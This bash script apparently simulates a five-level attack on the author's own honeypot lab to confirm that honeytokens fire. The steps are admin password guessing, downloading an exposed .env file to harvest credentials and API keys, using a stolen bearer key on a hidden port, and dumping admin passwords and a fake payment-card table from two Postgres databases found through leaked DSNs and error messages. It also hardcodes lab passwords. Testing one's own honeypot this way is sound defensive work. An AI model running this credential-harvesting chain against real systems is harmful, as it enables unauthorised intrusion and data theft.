#!/usr/bin/env bash
# =============================================================================
# Nordlys honeylab — FULL attack simulation, all 5 bait levels.
# Authorised use only: attacks OUR OWN honeypot to watch the honeytokens fire.
#
# YOU provide the host. Everything is built from it.
#   ./full_attack.sh <host> [scheme]
#   ./full_attack.sh 51-21-205-149.sslip.io           # public host, https
#   ./full_attack.sh www.nordlys.local http           # inside the lab, http
#
# Each step prints the real command it runs (the "$ ..." line) before running it.
#
# Reachability by where you run it (see the notes at the bottom):
#   - Levels 1-2 + the SSH step: work against the public host.
#   - Level 3 needs port 62584 reachable on the host (publish it, or run inside).
#   - Levels 4-5 hit Postgres, which is internal-only; override the DSNs below
#     or run this from the attacker container on the lab network.
#
# Override any of these if the DBs / lvl3 port live elsewhere:
#   LVL3_HOST=  APP_DB_DSN=  SECRETS_DB_DSN=
# =============================================================================
set -u

HOST="${1:?usage: full_attack.sh <host> [scheme]   (bare host, no https://)}"
SCHEME="${2:-https}"
HOST="${HOST#http://}"; HOST="${HOST#https://}"; HOST="${HOST%%/*}"   # tolerate a pasted URL
BASE="$SCHEME://$HOST"
API="$BASE/api/v1"
# The level-3 env server is a raw Flask listener on 62584 (no TLS, not behind Caddy):
LVL3_HOST="${LVL3_HOST:-$HOST}"
LVL3="http://$LVL3_HOST:62584/api/internal/ACVgCzN6vBBFjZFUiJGt/"
PAUSE="${PAUSE:-1}"
C=(curl -sk --max-time 15)
export PGCONNECT_TIMEOUT="${PGCONNECT_TIMEOUT:-6}"   # so psql fails fast on an unreachable DB instead of hanging

pause(){ [ "$PAUSE" = 1 ] && { echo; read -rp ">>> [enter] for next level <<< " _; } || true; }
banner(){ echo; echo "=================================================================="; echo "  $*"; echo "=================================================================="; }
# show: print the exact command about to run, so viewers see every step.
show(){ printf '   $ %s\n' "$*"; }
login(){ # login <user> <pass>
  show "curl -sk -d 'username=$1' --data-urlencode 'password=$2' $BASE/admin"
  "${C[@]}" -d "username=$1" --data-urlencode "password=$2" "$BASE/admin" \
    | grep -o "Signed in as [A-Za-z]*\|Invalid credentials\|Monitoring credentials required" \
    | head -1 | sed "s/^/   -> /" || echo "   -> (no recognisable response)"; }

banner "TARGET  $BASE    (lvl3 env: $LVL3_HOST:62584)"
echo "## connectivity check"
show "curl -sk -o /dev/null -w '%{http_code}' $BASE/"
code="$("${C[@]}" -o /dev/null -w '%{http_code}' "$BASE/")"
[ "$code" = "000" ] && { echo "  ERROR: can't reach $BASE (HTTP 000). Run from a host that can reach it, with a bare hostname."; exit 1; }
echo "   -> HTTP $code"
pause

# ---------------------------------------------------------------------------
banner "LEVEL 1 — guess the password at /admin"
echo "## POST admin / admin                       -> web.admin_login (level 1)"
login admin admin
pause

# ---------------------------------------------------------------------------
banner "LEVEL 2 — read the leaked /.env"
echo "## download the exposed secrets file"
show "curl -sk $BASE/.env"
"${C[@]}" "$BASE/.env" | tee /tmp/loot.env | grep -E "ADMIN_PASSWORD|API_KEY|DEPLOY_|DATABASE_URL" | sed 's/^/   /'
envval(){ grep -E "^$1=" /tmp/loot.env | head -1 | cut -d= -f2-; }
ADMIN_PW="$(envval ADMIN_PASSWORD)"; API_KEY="$(envval NORDLYS_API_KEY)"
SSH_USER="$(envval DEPLOY_SSH_USER)"; SSH_PASS="$(envval DEPLOY_SSH_PASS)"; SSH_HOST="$(envval DEPLOY_HOST)"
DB_URL="$(envval DATABASE_URL)"
echo "## POST admin / <leaked ADMIN_PASSWORD>     -> web.admin_login (level 2)"
login admin "$ADMIN_PW"
pause

# ---------------------------------------------------------------------------
banner "LEVEL 3 — stolen API key unlocks an env file on an uncommon port"
echo "## key against the main API                 -> api.honey_key_used"
show "curl -sk -H 'Authorization: Bearer $API_KEY' $API/shipments"
"${C[@]}" -H "Authorization: Bearer $API_KEY" "$API/shipments" >/dev/null && echo "   -> (fired)"
echo "## GET the env on the uncommon port         -> web.lvl3_env"
show "curl -sk -H 'Authorization: Bearer $API_KEY' $LVL3"
L3="$("${C[@]}" -H "Authorization: Bearer $API_KEY" "$LVL3")"; echo "$L3" | sed 's/^/   /'
L3_USER="$(printf '%s' "$L3" | grep -E '^ADMIN_USER='     | cut -d= -f2- | tr -d '\r')"
L3_PASS="$(printf '%s' "$L3" | grep -E '^ADMIN_PASSWORD=' | cut -d= -f2- | tr -d '\r')"
echo "## POST ${L3_USER:-Nami} / <lvl3 password>  -> web.admin_login (level 3)"
login "${L3_USER:-Nami}" "${L3_PASS:-k5GvTMRYKyu1pYe3jtoF}"
pause

# ---------------------------------------------------------------------------
banner "LEVEL 4 — the /.env DB address holds the admin row"
APP_DB_DSN="${APP_DB_DSN:-$DB_URL}"
echo "## list tables in the looted database"
show "psql '$APP_DB_DSN' -c '\\dt'"
psql "$APP_DB_DSN" -c '\dt' 2>&1 | sed 's/^/   /'
echo "## SELECT the honey table                   -> db.honey_table_read"
show "psql '$APP_DB_DSN' -c 'SELECT * FROM payment_cards_backup;'"
psql "$APP_DB_DSN" -c 'SELECT * FROM payment_cards_backup;' 2>&1 | sed 's/^/   /'
echo "## read the level-4 admin row"
show "psql '$APP_DB_DSN' -tAc \"SELECT password FROM admin_credentials WHERE username='Luffy';\""
L4_PASS="$(psql "$APP_DB_DSN" -tAc "SELECT password FROM admin_credentials WHERE username='Luffy';" 2>/dev/null | tr -d '[:space:]')"
echo "   -> ${L4_PASS:-<read failed>}"
echo "## POST Luffy / <db password>               -> web.admin_login (level 4)"
login Luffy "${L4_PASS:-B62xg1rVKap9Np0Mh7Pz}"
pause

# ---------------------------------------------------------------------------
banner "LEVEL 5 — an API error reveals a second DB on a different host"
echo "## trigger the API error that leaks the hidden DB host"
show "curl -sk -X DELETE -H 'Authorization: Bearer $API_KEY' $API/shipments/1"
ERR="$("${C[@]}" -X DELETE -H "Authorization: Bearer $API_KEY" "$API/shipments/1")"; echo "   -> $ERR"
# Pull host AND port out of the error (e.g. "51.21.205.149:5433"); default the port to 5432.
SEC_ADDR="$(printf '%s' "$ERR" | grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}(:[0-9]+)?' | head -1)"
SEC_HOST="${SEC_ADDR%%:*}"; SEC_PORT="${SEC_ADDR#*:}"; [ "$SEC_PORT" = "$SEC_ADDR" ] && SEC_PORT=5432
SECRETS_DB_DSN="${SECRETS_DB_DSN:-postgresql://postgres:secrets-admin-only@${SEC_HOST:-172.30.0.50}:${SEC_PORT}/nordlys}"
echo "## read the admin row from the secrets DB"
psql "$SECRETS_DB_DSN" -c 'SELECT * FROM admin_credentials;' 2>&1 | sed 's/^/   /'
show "psql '$SECRETS_DB_DSN' -tAc \"SELECT password FROM admin_credentials WHERE username='Zoro';\""
L5_PASS="$(psql "$SECRETS_DB_DSN" -tAc "SELECT password FROM admin_credentials WHERE username='Zoro';" 2>/dev/null | tr -d '[:space:]')"
echo "   -> ${L5_PASS:-<read failed>}"
echo "## POST Zoro / <secrets-db password>        -> web.admin_login (level 5)"
login Zoro "${L5_PASS:-eGkJop9kVDiKWcfdXXh6}"
pause

# ---------------------------------------------------------------------------
banner "LOOT — the admin_credentials we recovered from both databases"
echo "## app database (level 4 — Luffy):"
show "psql '$APP_DB_DSN' -c 'SELECT * FROM admin_credentials;'"
psql "$APP_DB_DSN" -c 'SELECT * FROM admin_credentials;' 2>&1 | sed 's/^/   /'
echo
echo "## secrets database (level 5 — Zoro):"
show "psql '$SECRETS_DB_DSN' -c 'SELECT * FROM admin_credentials;'"
psql "$SECRETS_DB_DSN" -c 'SELECT * FROM admin_credentials;' 2>&1 | sed 's/^/   /'

banner "DONE — open /dashboard · /activity · /sessions"